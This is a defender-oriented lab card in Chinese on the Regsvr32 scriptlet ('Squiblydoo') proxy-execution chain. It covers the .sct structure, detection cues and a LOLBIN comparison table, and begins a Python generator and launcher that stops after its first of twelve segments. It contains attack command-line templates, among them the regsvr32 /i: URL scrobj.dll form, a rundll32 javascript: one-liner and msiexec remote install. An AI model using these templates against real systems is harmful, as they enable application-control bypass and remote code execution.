# Regsvr32 scriptlet 启动链与 LOLBIN 对照（R-C2X-177）

语言/运行时：Windows 内置 `regsvr32.exe` + `scrobj.dll`（scriptlet XML/JScript）；随附 Python 3.11+ 单文件生成、校验与回环自检程序 ｜ 平台与架构：Windows 10/11 x64（`regsvr32.exe`、`scrobj.dll` 系统自带） ｜ 依赖与版本：`regsvr32.exe`、`scrobj.dll`、Windows Script Host JScript 引擎（Windows 10 22H2 / Windows 11 自带，无独立版本号）；Python 3.11+（仅标准库） ｜ 前提与权限：无需管理员；仅已授权隔离靶场或本机回环；`regsvr32` 与 `scrobj.dll` 未被 AppLocker/WDAC/ASR 策略禁用；使用自编 `.sct` 与自建回环 HTTP 服务 ｜ 动作：按配置生成自编 `.sct`（XML `scriptlet` + `registration classid` + JScript CDATA 中 `WScript.Shell.Run`）→ 静态解析校验 → 构造远程 `/s /n /u /i:"<SCT_URL>" scrobj.dll` 与本地 `/s /i:"<SCT_FILE>" scrobj.dll` 命令行 → 输出 6 行 LOLBIN 对照表 → 可选启动回环 HTTP 服务与 `regsvr32.exe`，映射策略拦截、代理拦截 `0x80004005` 与超时失败分支 ｜ 占位符：`<SCT_FILE>`、`<SCT_URL>`、`<GUID>`、`<COMMAND>`、`<C2_HOST>`、`<LISTEN_HOST>`、`<LOCAL_PORT>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应交接需求 R-C2X-177，面向防守方学习与隔离靶场教学，说明 Regsvr32 scriptlet（公开资料常称 Squiblydoo 形态）的启动链、`.sct` 模板结构、远程与本地两种命令行、失败分支，以及 5 个同类 LOLBIN 的横向对照。调用链是：`regsvr32.exe` 以 `/i:"<SCT_URL>"` 或 `/i:"<SCT_FILE>"` 把参数交给 `scrobj.dll` 的 `DllInstall`，`scrobj.dll` 解析 XML scriptlet 的 `<registration classid="{<GUID>}">` 与 `<script language="JScript">` 内 CDATA 脚本，再由 JScript 引擎执行 `new ActiveXObject("WScript.Shell").Run("<COMMAND>",0,false)`（ATT&CK T1218.010，父技术 T1218 System Binary Proxy Execution）。`regsvr32.exe` 为微软签名系统二进制，可借已安装的 `scrobj.dll` 完成脚本加载，因此成为"系统二进制代理执行"的典型观测对象。

本卡附带单文件 `regsvr32_chain_check.py`：只用 Python 3.11+ 标准库，按四层配置注入生成自编 `.sct` 模板并静态解析校验（XML 声明、`scriptlet`/`registration`/`script` 结构、GUID 规范化、JScript 调用特征、CDATA 与命令转义、残留占位符与 DOCTYPE/ENTITY 拒绝）；构造远程与本地两种 `regsvr32.exe` 命令行；内置 6 行 LOLBIN 对照目录（本卡 `regsvr32.exe` 与 `cmstp.exe`、`mshta.exe`、`rundll32.exe`、`hh.exe`、`msiexec.exe`）并用 `--table` 渲染为 Markdown 表格；可在 `127.0.0.1` 启动提供 `/<FILE>.sct` 的回环 HTTP 服务、启动 `regsvr32.exe`（仅 Windows），并把 `CreateProcess` 的 WinError 1260、策略/ACL 拒绝、代理拦截返回 `0x80004005`、`0x80040154` 与超时映射为 D02 退出码与短码。`--selftest` 只在内存中生成、解析与断言，不写文件、不监听端口、不启动 `regsvr32.exe`。

**边界**：全部示例只使用 `127.0.0.1`、私网地址、`.test` 保留域名、占位符路径与自编测试命令；不写真实域名、公网 IP、凭据、令牌、密钥与外部服务地址；`.sct` 内只放自编的标记文件测试命令，不含真实下载地址或真实恶意载荷。`--write`、`--serve`、`--launch` 只允许在已授权隔离靶场对自建文件与回环服务使用，并按文末「清理与回滚」删除产物。配置、日志、退出码、分段与注释按 [公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）、[数据契约](../../../../../项目文档/数据契约.md)「代码卡」与 [写作规范](../../../../../项目文档/写作规范.md)。证据状态：**文档核对**——机制描述来自微软公开参数语义、MITRE ATT&CK 编号与库内 Sysmon 检测配置；程序仅做静态编写与语法核对，未在 Windows 实机运行 `regsvr32.exe`，未采集 Sysmon/AppLocker/AMSI/代理事件。

### 调用链关键约定与易错点

1. **regsvr32 参数与 `scrobj.dll` 加载**。`regsvr32.exe` 是系统自带 COM 注册工具，最后一个参数 `scrobj.dll` 指向 Windows Script Component 运行时；`/i:` 把后续字符串作为参数传给 `DllInstall`，`scrobj.dll` 再解析 XML scriptlet 并将 `<script language="JScript">` 的 CDATA 交给 JScript 引擎。`/s` 静默、`/n` 不调用 `DllRegisterServer`、`/u` 走卸载路径，公开模板固定写 `/s /n /u /i:"<SCT_URL>" scrobj.dll`，本地变体为 `/s /i:"<SCT_FILE>" scrobj.dll`。脚本内 `new ActiveXObject("WScript.Shell").Run("<COMMAND>",0,false)` 中 `0` 为隐藏窗口、`false` 为不等待子进程。参数组合的细节随 Windows 版本与 `scrobj.dll` 实现可能不同，复现与检测以实际进程命令行和 `scrobj.dll` 模块加载为准。
2. **`.sct` 模板结构与 XML 约束**。单行 XML 声明 `<?xml version="1.0"?>` 必须位于首字节；结构固定为 `scriptlet → registration(classid="{<GUID>}") → script(language="JScript") → CDATA`。`<COMMAND>` 放进 JScript 双引号字符串前必须转义反斜杠与双引号（`\` → `\\`、`"` → `\"`），且反斜杠先于引号替换，否则会破坏刚插入的转义符；命令位于 CDATA 内不得包含 `]]>`，否则提前结束 CDATA 破坏 XML。`<GUID>` 只作示例测试值，不与真实 COM 注册项关联；`classid` 必须是 `{8-4-4-4-12}` 十六进制形式，花括号与大小写在规范化后统一。
3. **远程拉取与网络路径**。`/i:"<SCT_URL>"` 时由 `regsvr32.exe` 发起 HTTP 请求取回 scriptlet，主机/端口/路径对应 `<HOST>`、`<LOCAL_PORT>` 与 `<FILE>.sct`，本机不一定落地 `.sct` 文件；本地模式只读 `<SCT_FILE>`，通常无网络连接（除非 `<COMMAND>` 自身发起）。靶场由本卡回环 HTTP 服务提供单个 `/<FILE>.sct` 路由，监听 `<LISTEN_HOST>:<LOCAL_PORT>`，不绑定公网地址、不提供 TLS；本卡把 `<SCT_URL>` 的 scheme 限定为 `http`，并绑定其主机、端口、末段文件名分别等于 `<C2_HOST>`、`<LOCAL_PORT>` 与 `<SCT_FILE>` 文件名，避免监听与目标地址错位。
4. **失败分支：`scrobj.dll` 被 AppLocker/攻击面减少规则阻止**。AppLocker EXE/DLL 规则、WDAC 或 SRP 可在 `CreateProcess` 阶段拒绝 `regsvr32.exe`（WinError 1260 `ERROR_ACCESS_DISABLED_BY_POLICY`，本卡映射 `E_PERM(4)` 并记 `launch.blocked`），也可在模块加载阶段阻止 `scrobj.dll`（AppLocker 事件 8004；进程已启动但返回非 0 HRESULT，常见 `0x80070005`、`0x80040154` 或 `0x80004005`）；Windows Defender 攻击面减少（ASR）规则与 AMSI 脚本扫描也可在 scriptlet/JScript 阶段拦截。`/s` 会抑制弹窗与界面提示，不能凭进程无输出判断脚本已执行，应以回环服务请求日志、子进程创建与 `scrobj.dll` 模块加载事件互证。
5. **失败分支：`/i:` URL 被代理拦截返回 `0x80004005`**。企业代理、PAC 或防火墙拦截 `<SCT_URL>` 时，`regsvr32.exe` 取不到 scriptlet，进程常以 `0x80004005`（`E_FAIL`）退出；本卡将其映射为退出码 2、短码 `E_NET`，`launch.exit` 日志保留 `hresult=0x80004005` 并提示代理拦截或拉取失败。该返回值并非代理拦截专属：scriptlet 内脚本错误、JScript 异常同样可能返回 `0x80004005`，需结合服务端是否收到 `GET /<FILE>.sct`、代理拦截日志与子进程结果区分；HTTPS/自签证书还会受受信任根与证书校验影响。
6. **命令行检测特征**。首要线索是 Sysmon 1（`ProcessCreate`）与 Security 4688 中 `Image` 以 `\regsvr32.exe` 结尾且 `CommandLine` 同时出现 `/i:`、`scrobj.dll` 与 `http://`/`https://`（远程），或 `/i:` 加 `.sct` 路径（本地）；父进程常为文档宿主、浏览器、脚本宿主或 `explorer.exe`，随后出现 `<COMMAND>` 子进程（如 `cmd.exe`、`powershell.exe`）。合法安装程序也会用 `regsvr32.exe /s <DLL>` 注册 COM DLL，通常不含 `/i:`、`scrobj.dll` 与 URL 组合，误报需结合路径、签名与父进程判断。
7. **内存与模块观测**。`scrobj.dll` 加载可由 Sysmon 7（`ImageLoad`）与库内 Sysmon 配置 [include_squiblydoo.xml](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/7_image_load/include_squiblydoo.xml) 命中（`ImageLoaded` 以 `scrobj.dll` 结尾或 `OriginalFileName` 为 `scrobj.dll`）；scriptlet 解析与 JScript 执行还会加载 `jscript.dll`/`jscript9.dll`、`mshtml.dll`、`urlmon.dll`/`wininet.dll` 等模块，内存扫描可见 scriptlet XML、`WScript.Shell` 与命令字符串特征。模块加载与内存特征本身噪声较高，需与命令行、网络、子进程时间线对齐。ATT&CK 映射 `T1218.010`（Regsvr32）与父技术 `T1218`（System Binary Proxy Execution）。
8. **LOLBIN 横向对照**。同一类"系统签名二进制代理执行"还包括 `cmstp.exe /s <INF_FILE>`（T1218.003）、`mshta.exe <HTA_URL>`（T1218.005）、`rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication"`（T1218.011，新版 Windows 已限制该组合）、`hh.exe <CHM_FILE>`（T1218.001）与 `msiexec.exe /i <MSI_URL>`（T1218.007）。对照表列出命令行模板、所需文件、默认是否可出网、ATT&CK 子技术与缓解措施，按"是否带 URL / 是否自带出网能力 / 是否需要落地文件"横向布置规则。
9. **本卡程序约定**。所有占位符按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 默认值」四层合并，空字符串视为未设置；`--selftest`、`--table` 与 `--help` 不产生文件与网络副作用；`--write` 拒绝覆盖已有文件，除非加 `--force`；`--serve` 仅允许 `remote` 模式且只监听 `<LISTEN_HOST>:<LOCAL_PORT>`；`--launch` 只在 Windows 调用 `regsvr32.exe`，非 Windows 退出 1（`E_ARG`）；`--max-requests` 默认 1（远程 regsvr32 通常只取一次 `.sct`），0 表示持续服务到 Ctrl+C 或启动时跳过等待。

## 配置、占位符与日志

只列本卡用到的占位符：D02 已有的 `<C2_HOST>`、`<LISTEN_HOST>`、`<LOCAL_PORT>`、`<CONFIG_FILE>`、`<LOG_LEVEL>`，以及按需求行与 D02 命名规则在卡内新增的 `<SCT_FILE>`、`<SCT_URL>`、`<GUID>`、`<COMMAND>`（跨卡复用前应先登记到 D02 第 2 节并同步 D18 术语表）。需求行中的 `<HOST>` 在本卡统一写作 `<C2_HOST>`，`<FILE>.sct` 取 `<SCT_FILE>` 的文件名。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<SCT_FILE>`（本卡新增） | path，默认 `./out/lab.sct`；1–260 字符、无空字节、以 `.sct` 结尾 | `sct_file` | `CSKF_SCT_FILE` | `CSKF_SCT_FILE_DEFAULT` | `--sct-file` | `--write` 输出文件、`--launch --mode local` 本地目标；文件名组成回环路由与 `<SCT_URL>` 末段 |
| `<SCT_URL>`（本卡新增） | url，默认 `http://127.0.0.1:8080/lab.sct`；绝对 `http://`，≤512，仅回环/私网/`.test`，无 userinfo、查询串与片段 | `sct_url` | `CSKF_SCT_URL` | `CSKF_SCT_URL_DEFAULT` | `--sct-url` | 远程 `/i:` 参数；主机须等于 `<C2_HOST>`、端口须等于 `<LOCAL_PORT>`、路径须为 `/<FILE>.sct` 且文件名同 `<SCT_FILE>` |
| `<GUID>`（本卡新增） | string，默认 `11111111-2222-3333-4444-555555555555`；`8-4-4-4-12` 十六进制，可带花括号，规范化为大写 | `guid` | `CSKF_GUID` | `CSKF_GUID_DEFAULT` | `--guid` | 写入 `registration classid="{<GUID>}"`；仅测试 GUID，不与真实 COM 注册项关联 |
| `<COMMAND>`（本卡新增） | string，默认 `cmd.exe /c echo cskf-lab-marker>%TEMP%\cskf-regsvr32-marker.txt`；1–512 字符单行，不含 `<`、`]]>`、CR/LF/NUL | `command` | `CSKF_COMMAND` | `CSKF_COMMAND_DEFAULT` | `--command` | JScript `WScript.Shell.Run` 启动命令；仅自编测试命令，生成时按 JScript 规则转义 |
| `<C2_HOST>`（D02 2.2） | host，默认 `127.0.0.1`；回环/私网/链路本地或 `localhost`/`.test` | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` | `--c2-host` | `<HOST>` 的 D02 写法；须与 `<SCT_URL>` 主机一致 |
| `<LISTEN_HOST>`（D02 2.6） | host，默认 `127.0.0.1`；拒绝通配 `0.0.0.0`、组播与保留地址 | `listen_host` | `CSKF_LISTEN_HOST` | `CSKF_LISTEN_HOST_DEFAULT` | `--listen-host` | 回环测试 HTTP 服务绑定地址 |
| `<LOCAL_PORT>`（D02 2.6） | uint16，默认 `8080`；1–65535 | `local_port` | `CSKF_LOCAL_PORT` | `CSKF_LOCAL_PORT_DEFAULT` | `--local-port` | 回环服务端口，须与 `<SCT_URL>` 端口一致 |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认；显式指定不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与 `NaN`/`Infinity` |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |

程序自有开关：`--help`（打印用法退出 0）、`--selftest`（默认动作，离线内存自检）、`--table`（打印 LOLBIN 对照 Markdown 表到 stdout）、`--write`（生成并写入 `<SCT_FILE>`）、`--serve`（启动回环测试服务，仅 `remote` 模式）、`--launch`（启动 `regsvr32.exe`，仅 Windows）、`--mode remote|local`（启动形态，默认 `remote`）、`--max-requests 0..100`（默认 1，回环服务收满该数量请求后停止；0 表示持续运行到 Ctrl+C，带 `--launch` 时跳过等待）、`--timeout 1..300`（默认 30 秒，用于服务等待与 `regsvr32.exe` 等待）、`--force`（允许覆盖已存在的 `<SCT_FILE>`）。错误分类：未知/缺值参数、格式不符、越界、`log_level`/`mode` 非枚举、显式配置不存在退出 1（`E_ARG`）；JSON 语法错误、BOM、非 UTF-8、重复键、`NaN`/`Infinity`、顶层非对象、空文件、超 1 MiB、字段类型不符及环境数字解析失败退出 3（`E_JSON`/`E_VERIFY`）；配置读取权限被拒、回环端口绑定失败与写入 `.sct` 被拒退出 4（`E_PERM`）；`regsvr32.exe` 不在 PATH 或本地 `.sct` 缺失退出 1（`E_NOT_FOUND`）；服务等待或进程等待超时退出 2（`E_TIMEOUT`）；`regsvr32.exe` 返回 `0x80004005` 退出 2（`E_NET`）。

### LOLBIN 对照表

同一张表也是程序 `--table` 的输出（`LOLBIN_CATALOG` 与 `render_lolbin_table` 的唯一来源），含本卡 `regsvr32.exe` 与需求行列出的 5 个对照对象：

| LOLBIN | 命令行模板 | 所需文件 | 默认是否可出网 | ATT&CK 子技术 | 缓解措施 |
| --- | --- | --- | --- | --- | --- |
| `regsvr32.exe` | `regsvr32.exe /s /n /u /i:"http://<C2_HOST>:<LOCAL_PORT>/<FILE>.sct" scrobj.dll` | `.sct` scriptlet（本地文件或 `/i:` 指定 URL） | 是（`/i:` 指向 URL 时由 regsvr32 自身拉取） | `T1218.010`（Regsvr32） | AppLocker/WDAC 限制 `regsvr32.exe` 与 `scrobj.dll`；ASR/Defender 规则拦截 scriptlet；监控 `/i:` + `scrobj.dll` + `http` 命令行组合 |
| `cmstp.exe` | `cmstp.exe /s <INF_FILE>` | `.inf`（含 `[DefaultInstall]` 与命令/注册段） | 否（默认只读本地 INF；INF 内命令可再发起网络访问） | `T1218.003`（CMSTP） | AppLocker/WDAC 限制 `cmstp.exe`；监控 `cmstp.exe /s` 与非标准目录 INF；移除不必要 CMSTP 组件 |
| `mshta.exe` | `mshta.exe <HTA_URL>` | `.hta`（HTML + JScript/VBScript，本地或 URL） | 是（URL 参数或脚本内 `ServerXMLHTTP`/`XMLHttpRequest` 均可出网） | `T1218.005`（Mshta） | AppLocker/WDAC 阻止 `mshta.exe`；限制 `.hta` 执行与下载区启动；监控命令行含 `http`、`.hta` 与子进程 |
| `rundll32.exe` | `rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication"` | 无独立文件（`javascript:` 内联脚本，`mshtml` 解释） | 是（脚本内可发起网络请求；新版 Windows 已限制该组合） | `T1218.011`（Rundll32） | 安装更新后系统限制 `javascript:`/`mshtml` 组合；监控 `rundll32.exe` 命令行含 `javascript:`、`mshtml`、`RunHTMLApplication` |
| `hh.exe` | `hh.exe <CHM_FILE>` | `.chm`（编译 HTML 帮助文件） | 否（默认只读本地 CHM；CHM 内脚本/跳转可再联网） | `T1218.001`（Compiled HTML File） | 限制 `hh.exe` 与 `.chm` 来源；禁止从下载/临时目录打开；监控 `hh.exe` 父进程与子进程 |
| `msiexec.exe` | `msiexec.exe /i <MSI_URL>` | `.msi`（Windows Installer 包，本地或 URL） | 是（`/i` 参数可为 http(s) URL，由 `msiexec` 拉取） | `T1218.007`（Msiexec） | AppLocker/WDAC 限制 `msiexec.exe`；经代理/防火墙限制 MSI 远程来源；监控 `msiexec.exe` 连网与子进程 |

条件：仅在隔离靶场文档与 `--table` 输出中使用；表中 `<FILE>.sct` 取 `<SCT_FILE>` 文件名，`<INF_FILE>`、`<HTA_URL>`、`<CHM_FILE>`、`<MSI_URL>` 为对照行占位写法，不在本卡配置中取值；所有地址示例仅回环，不写公网服务。
检测/噪声：本表是文档与 `--table` 的静态输出，不产生进程或网络事件；`--table` 只写 `stdout` 与一条 `table.printed` 日志，不访问文件与网络；表中缓解措施是策略方向，具体规则名、GUID 与事件字段以目标系统版本为准。

隔离靶场 `cskf.json` 示例（字段只含本卡用到项，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实令牌、凭据、外部主机与真实命令）：

```json
{
  "sct_file": "./out/lab.sct",
  "sct_url": "http://127.0.0.1:8080/lab.sct",
  "guid": "11111111-2222-3333-4444-555555555555",
  "command": "cmd.exe /c echo cskf-lab-marker>%TEMP%\\cskf-regsvr32-marker.txt",
  "c2_host": "127.0.0.1",
  "listen_host": "127.0.0.1",
  "local_port": 8080,
  "mode": "remote",
  "log_level": "INFO"
}
```

条件：仅在隔离靶场临时目录使用，测试后连同生成的 `.sct` 一起删除，不提交入库；`local_port` 在 JSON 中必须是整数（布尔或字符串按 `E_VERIFY` 拒绝），环境变量与命令行按十进制解析；默认 `./cskf.json` 不存在时跳过 JSON 层并记 WARN，显式指定缺失退出 1；JSON 块按 RFC 8259 不支持注释与尾随逗号。
检测/噪声：读取配置只访问该单个文件，不产生网络连接或进程；`config.loaded` 只记 `sct_file`、`sct_url`、GUID、`mode`、主机、端口、日志级别与命令长度，不输出配置文件原文与命令正文；未知字段只记字段名不记值。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `regsvr32check`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`remote_addr`、`bytes`、`duration_ms`。事件名：`config.loaded`、`config.unknown_field`（WARN）、`config.default_missing`（WARN）、`table.printed`、`sct.written`、`server.listen`、`http.request`、`http.peer_closed`（DEBUG）、`server.timeout`、`server.stop`、`launch.cmd`、`launch.exit`、`launch.blocked`、`launch.failed`、`launch.timeout`、`selftest.begin`、`selftest.sct`（DEBUG）、`selfcheck.ok`、`interrupted`、`fatal`。这些是**本程序自产日志**，不是 Windows 事件日志或 Sysmon 记录。

一条虚构的成功流程日志示例（时间戳、字节数、端口与 `command_len` 均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"regsvr32check","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: sct_file=./out/lab.sct sct_url=http://127.0.0.1:8080/lab.sct guid={11111111-2222-3333-4444-555555555555} mode=remote c2_host=127.0.0.1 listen_host=127.0.0.1 local_port=8080 log_level=INFO command_len=63 json_loaded=true"}
{"ts":"2026-12-23T08:00:00.110Z","level":"INFO","component":"regsvr32check","event":"selftest.begin","session_id":"","task_id":"","rc":0,"msg":"offline regsvr32 scriptlet self-check"}
{"ts":"2026-12-23T08:00:00.120Z","level":"INFO","component":"regsvr32check","event":"selfcheck.ok","session_id":"","task_id":"","rc":0,"msg":"offline regsvr32 self-check passed (no network, no regsvr32)"}
{"ts":"2026-12-23T08:00:01.100Z","level":"INFO","component":"regsvr32check","event":"sct.written","session_id":"","task_id":"","rc":0,"msg":"sct written: mode=remote bytes=254"}
{"ts":"2026-12-23T08:00:02.000Z","level":"INFO","component":"regsvr32check","event":"server.listen","session_id":"","task_id":"","rc":0,"msg":"loopback server listening on http://127.0.0.1:8080 routes=/lab.sct"}
{"ts":"2026-12-23T08:00:02.300Z","level":"INFO","component":"regsvr32check","event":"http.request","session_id":"","task_id":"","rc":0,"msg":"GET /lab.sct status=200 ua=","remote_addr":"127.0.0.1:51500","bytes":254}
{"ts":"2026-12-23T08:00:02.350Z","level":"INFO","component":"regsvr32check","event":"launch.cmd","session_id":"","task_id":"","rc":0,"msg":"regsvr32 command: regsvr32.exe /s /n /u /i:\"http://127.0.0.1:8080/lab.sct\" scrobj.dll"}
{"ts":"2026-12-23T08:00:02.600Z","level":"INFO","component":"regsvr32check","event":"launch.exit","session_id":"","task_id":"","rc":0,"msg":"regsvr32 exited normally"}
```

条件：仅在已授权隔离靶场运行程序时查看；`stderr` 重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验；`--log-level DEBUG` 才会出现 `selftest.sct` 与 `http.peer_closed`；示例中 `ua=` 为空表示请求未带 User-Agent 头，实际值随系统与 URL 下载路径变化，不作固定特征。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 不含配置原文、命令正文、`.sct` 正文与任何凭据，`remote_addr` 只写 `IP:端口`，请求路径不记录查询串；`launch.cmd` 记录程序构造的命令行，用于与 Sysmon 1 的 `CommandLine` 对照。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--table`；`--selftest` 全部通过并输出 `self-check ok`；`--write`/`--serve`/`--launch` 全部完成；Ctrl+C 中断持续服务 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数、缺值、`log_level`/`mode` 非法、GUID 非 8-4-4-4-12、`sct_file` 不以 `.sct` 结尾、`sct_url` 非本地 `http`/含查询串/末段文件名不一致/主机不等于 `c2_host`/端口不等于 `local_port`、`c2_host`/`listen_host` 非回环或私网、命令含 `<`/`]]>`/换行、端口越界、`--serve` 非 `remote` 模式、非 Windows `--launch`、`--write` 目标已存在未加 `--force`、`regsvr32.exe` 不在 PATH 或本地 `.sct` 缺失（`E_NOT_FOUND`） |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | `regsvr32.exe` 返回 `0x80004005`（`/i:` URL 被代理拦截或拉取失败、scriptlet 执行失败）记 `E_NET`；`regsvr32.exe` 等待超过 `--timeout` 或回环服务未在超时内收满请求（`E_TIMEOUT`）；`regsvr32.exe` 其他非 0 返回值、文件写入异常、未预期异常（`E_INTERNAL`） |
| 3 | `E_JSON` / `E_VERIFY` | 配置 JSON 语法错误、BOM、非 UTF-8、重复键、`NaN`/`Infinity`、顶层非对象、空文件或超 1 MiB（`E_JSON`）；JSON 字段类型不符、环境变量数字解析失败、生成的 `.sct` 未通过结构/调用/占位符校验、`regsvr32.exe` 返回 `0x80040154`（`scrobj.dll` 未注册或被禁用）（`E_VERIFY`） |
| 4 | `E_PERM` | 配置读取被拒、回环端口绑定失败或占用、写入 `.sct` 被拒；`regsvr32.exe` 被 AppLocker/WDAC/SRP 拦截（WinError 1260）或访问被拒（WinError 5）；`regsvr32.exe` 返回 `0x80070005`（策略/ACL 拒绝 `scrobj.dll` 或脚本执行） |

构建：无编译步骤（Python 3.11+ 仅标准库；保存为 `regsvr32_chain_check.py` 后可用 `python -m py_compile regsvr32_chain_check.py` 做语法检查，`__pycache__` 用后删除）；实际 `--launch` 验证需 Windows 10/11 x64 自带的 `regsvr32.exe` 与 `%SystemRoot%\System32\scrobj.dll`，不产生需提交的二进制产物。

校验：`python regsvr32_chain_check.py --selftest`（离线内存自检，不写文件、不监听端口、不启动 `regsvr32.exe`；期望 `stdout` 最后一行 `self-check ok: ...`、退出码 0；`stderr` 为 D02 JSON Lines，可用 `2>verify.jsonl` 后 `jq -c . verify.jsonl` 校验；非法参数/配置退出 1、3 或 4；本卡未在 Windows 实机运行 `regsvr32.exe`）。

## 代码单元

源码按职责分为 12 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行 `# regsvr32_chain_check.py 第 n/12 段` 注释）即得可由 `构建：`/`校验：` 命令处理的单文件程序 `regsvr32_chain_check.py`。第 1–3 段为 D02 日志、命令行与 JSON 配置加载，第 4–5 段为配置合并与字段校验，第 6–7 段为 `.sct` 模板生成与静态校验，第 8 段为 LOLBIN 对照目录，第 9 段为 `regsvr32.exe` 命令行与失败映射，第 10 段为回环测试服务，第 11 段为离线自检，第 12 段为动作编排与入口 `main`。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写。

### 1. 文件头、常量、受控错误与 JSON Lines 日志

本段给出 `regsvr32_chain_check.py` 的用途、标准库导入、D02 退出码、大小上限、隔离靶场默认值、字段与占位符正则、`CheckError` 类与 `emit_log`。`emit_log` 输出固定字段 JSON Lines 到 `stderr`，低于当前阈值丢弃，`msg`/`err` 截断到 256 字符，写失败不影响退出码；日志不打印配置原文、命令正文与 `.sct` 正文。

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# regsvr32_chain_check.py 第 1/12 段：文件头、常量、受控错误与 JSON Lines 日志
"""Regsvr32 scriptlet 启动链与 LOLBIN 对照离线教学与回环自检程序（Python 3.11+，仅标准库）。

在已授权隔离靶场中完成：按配置生成自编 .sct scriptlet 模板并静态校验；
构造 regsvr32.exe 远程 / 本地启动命令行；输出 6 行 LOLBIN 对照表；
可选在回环地址启动测试 HTTP 服务提供 .sct，并启动 regsvr32.exe 观察结果。
所有示例只用 127.0.0.1、私网地址、.test 保留域名、临时文件与自编文本，
不含真实域名、公网 IP、凭据、令牌、密钥或外部服务地址。
配置、日志与退出码按 R-C2X-D02 公共约定。
"""
from __future__ import annotations

import datetime
import errno
import http.server
import ipaddress
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import threading
import time
import urllib.parse
import xml.etree.ElementTree as ET
from dataclasses import dataclass, field, replace
from typing import Any, Callable

# D02 第 5.1 节退出码：0 成功、1 参数错误、2 网络/超时/内部错误、3 校验失败、4 权限不足。
EXIT_OK = 0
EXIT_ARG = 1
EXIT_INTERNAL = 2
EXIT_VERIFY = 3
EXIT_PERM = 4

# D02 第 4.1 节日志级别；低于阈值的日志不写 stderr。
LOG_LEVELS = {"DEBUG": 0, "INFO": 1, "WARN": 2, "ERROR": 3}
_LOG_STATE = {"threshold": 1}

# 大小上限：配置 1 MiB（D02）、单份 .sct 64 KiB（scriptlet 模板很小）。
MAX_CONFIG_BYTES = 1048576
MAX_SCT_BYTES = 65536

# 隔离靶场默认值；语义等同 D02 编译期默认宏，不得换成公网地址或真实文件路径。
DEFAULT_CONFIG_PATH = "./cskf.json"
DEFAULT_SCT_FILE = "./out/lab.sct"
DEFAULT_SCT_URL = "http://127.0.0.1:8080/lab.sct"
DEFAULT_GUID = "11111111-2222-3333-4444-555555555555"
DEFAULT_COMMAND = "cmd.exe /c echo cskf-lab-marker>%TEMP%\\cskf-regsvr32-marker.txt"
DEFAULT_C2_HOST = "127.0.0.1"
DEFAULT_LISTEN_HOST = "127.0.0.1"
DEFAULT_LOCAL_PORT = 8080
DEFAULT_MODE = "remote"
DEFAULT_LOG_LEVEL = "INFO"

# 字段格式正则：GUID 8-4-4-4-12 十六进制、主机名、纯十进制、残留占位符。
GUID_RE = re.compile(r"^[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}$")
HOST_RE = re.compile(r"^[A-Za-z0-9.-]{1,253}$")
DIGITS_RE = re.compile(r"^[0-9]{1,6}$")
PLACEHOLDER_RE = re.compile(r"<[A-Z][A-Z0-9_]{1,31}>")

# 配置 JSON 只接受本卡用到的 9 个字段；其他字段忽略但记一次 WARN。
KNOWN_CONFIG_FIELDS = {
    "sct_file", "sct_url", "guid", "command", "c2_host",
    "listen_host", "local_port", "mode", "log_level",
}

class CheckError(Exception):
    """受控错误：携带 D02 退出码、E_* 短码与原因，由 main 统一记 fatal。"""

    def __init__(self, code: int, short: str, detail: str) -> None:
        super().__init__(detail)
        # 退出码与短码分字段保存，便于日志与退出码各取所需
        self.code = code
        self.short = short
        self.detail = detail

def _json_escape(value: str) -> str:
    """把单行文本转成 JSON 字符串内容，不转义非 ASCII 字符。"""
    return json.dumps(value, ensure_ascii=False)[1:-1]

def emit_log(level: str, event: str, rc: int, msg: str, *,
             err: str | None = None, remote_addr: str | None = None,
             bytes_count: int | None = None,
             duration_ms: int | None = None) -> None:
    """按 D02 第 4 节向 stderr 写一条 JSON Lines；低于阈值或写失败不改退出码。

    component 固定为 regsvr32check，session_id/task_id 固定空串；可选字段仅在提供时输出。
    """
    if LOG_LEVELS.get(level, 3) < _LOG_STATE["threshold"]:
        # 低于当前级别的日志直接丢弃，避免调试细节淹没失败记录
        return
